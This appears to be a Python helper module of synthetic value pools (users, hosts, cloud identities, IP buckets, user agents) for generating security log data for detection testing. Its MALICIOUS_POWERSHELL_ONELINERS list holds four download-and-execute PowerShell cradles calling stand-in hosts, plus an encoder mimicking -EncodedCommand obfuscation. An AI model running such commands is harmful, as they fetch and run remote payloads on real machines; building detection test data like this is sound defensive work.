"""
Shared value pools for realistic field variation.

Nothing here is real threat intel. The IP/ASN buckets are illustrative
categories for our own labeling purposes (normal vs anomalous vs hosting),
not accurate geolocation or reputation data.
"""

import base64
import random

# ---- identities -----------------------------------------------------------

CORP_DOMAIN = "corp.local"

WINDOWS_USERS = [
    "jsmith", "mchen", "agupta", "rwilliams", "ktanaka", "dpatel", "lgarcia",
    "nkim", "swright", "obrien", "fmoreau", "hyoon", "tolsen", "vsingh",
]

WINDOWS_HOSTS = [f"WKS-{u.upper()}0{random.randint(1,3)}.{CORP_DOMAIN}" for u in WINDOWS_USERS]

AWS_ACCOUNT_IDS = ["123456789012", "234567890123", "345678901234"]
AWS_SERVICE_PRINCIPALS = ["svc-deploy", "svc-backup", "ci-cd-runner", "data-eng-analyst", "svc-monitoring"]

AZURE_SUBSCRIPTIONS = [
    "1111aaaa-2222-bbbb-3333-cccc4444dddd",
    "5555eeee-6666-ffff-7777-aaaa8888bbbb",
]
AZURE_SERVICE_PRINCIPAL_NAMES = ["ci-cd-runner-01", "backup-agent-svc", "monitoring-reader-svc"]

GCP_PROJECTS = ["prod-project-198234", "staging-project-552011"]
GCP_SERVICE_ACCOUNTS = [
    "terraform-runner@{proj}.iam.gserviceaccount.com",
    "backup-agent@{proj}.iam.gserviceaccount.com",
]

# ---- network ---------------------------------------------------------------

# Illustrative buckets only, not real GeoIP/ASN data.
IP_POOLS = {
    "corp_egress": ["203.0.113.{}".format(n) for n in range(10, 30)],           # normal corp NAT range
    "cloud_provider_normal": ["198.51.100.{}".format(n) for n in range(1, 20)],  # normal automation/CI egress
    "residential_travel": ["185.220.{}.{}".format(random.randint(50,60), n) for n in range(1, 15)],  # plausible new-geo travel
    "hosting_anomalous": ["45.153.160.{}".format(n) for n in range(1, 10)],       # VPS/hosting range, used for TP scenarios
}

USER_AGENTS = {
    "aws_cli": ["aws-cli/2.15.0 Python/3.11.6 Linux/6.1.0", "aws-cli/2.15.3 Python/3.12.1 Darwin/23.4.0"],
    "azure_cli": ["az-cli/2.60.0 (Linux; x86_64)", "az-cli/2.61.0 (Windows-NT)"],
    "gcp_sdk": ["google-api-go-client/0.5 gdeploy/1.0", "google-cloud-sdk/470.0.0"],
    "terraform": ["terraform-provider-aws/5.40.0", "terraform-provider-google/5.30.0"],
}

# ---- PowerShell payloads ----------------------------------------------------

MALICIOUS_POWERSHELL_ONELINERS = [
    "IEX (New-Object Net.WebClient).DownloadString('http://192.168.1.100/p.ps1')",
    "$c=New-Object Net.WebClient;$c.DownloadFile('http://45.153.160.4/stage2.exe','C:\\Users\\Public\\s.exe');Start-Process C:\\Users\\Public\\s.exe",
    "Invoke-WebRequest -Uri http://45.153.160.7/beacon -OutFile $env:TEMP\\upd.dll; rundll32 $env:TEMP\\upd.dll,Start",
    "$wc=New-Object System.Net.WebClient;IEX($wc.DownloadString('http://45.153.160.9:8080/loader'))",
]

BENIGN_POWERSHELL_ONELINERS = [
    "Get-HotFix | Where-Object {$_.InstalledOn -gt (Get-Date).AddDays(-30)} | Export-Csv C:\\Reports\\patch_status.csv",
    "Get-Service | Where-Object {$_.Status -eq 'Stopped' -and $_.StartType -eq 'Automatic'} | Restart-Service -ErrorAction SilentlyContinue",
    "Get-ChildItem C:\\Logs\\*.log | Where-Object {$_.LastWriteTime -lt (Get-Date).AddDays(-14)} | Remove-Item -Force",
    "Get-EventLog -LogName Application -Newest 200 | Export-Csv \\\\FILESRV01\\reports\\app_log_$(Get-Date -f yyyyMMdd).csv",
]

# ---- security tooling / management agents (for T1055, T1003, T1053.005) ----

KNOWN_SECURITY_VENDOR_IMAGES = [
    "C:\\Program Files\\Windows Defender\\MsMpEng.exe",
    "C:\\Program Files\\CrowdStrike\\CSFalconService.exe",
    "C:\\Program Files\\Elastic\\Agent\\elastic-agent.exe",
]

KNOWN_MGMT_AGENT_IMAGES = [
    "C:\\Windows\\CCM\\CcmExec.exe",
    "C:\\Windows\\System32\\GPScript.exe",
]

HELPDESK_HOSTS = ["WKS-HELPDESK01.corp.local", "WKS-HELPDESK02.corp.local"]
INTERNAL_TARGET_IPS = [f"10.20.{n}.{m}" for n in range(1, 5) for m in (10, 20, 30)]

# ---- IaC / inventory tooling (for T1098, T1526) ----

IAC_USER_AGENTS = ["terraform-provider-aws/5.40.0", "aws-sdk-go/1.51.0 (aws-cdk)"]
INVENTORY_TOOL_USER_AGENTS = ["steampipe/0.20.10", "cloud-custodian/0.9.34"]

# ---- azure / gcp identities (for T1562.001, T1537) -------------------------

AZURE_KNOWN_PLATFORM_ADMIN = "platform-admin-svc"
AZURE_UNFAMILIAR_IDENTITIES = ["contractor-temp-01", "svc-app-legacy"]

GCP_PARTNER_SERVICE_ACCOUNT = "partner-sync@external-partner.iam.gserviceaccount.com"


def encode_powershell(command: str) -> str:
    """Mirror -enc / -EncodedCommand: UTF-16LE then base64, same as real PowerShell."""
    return base64.b64encode(command.encode("utf-16-le")).decode("ascii")


def pick(pool):
    return random.choice(pool)
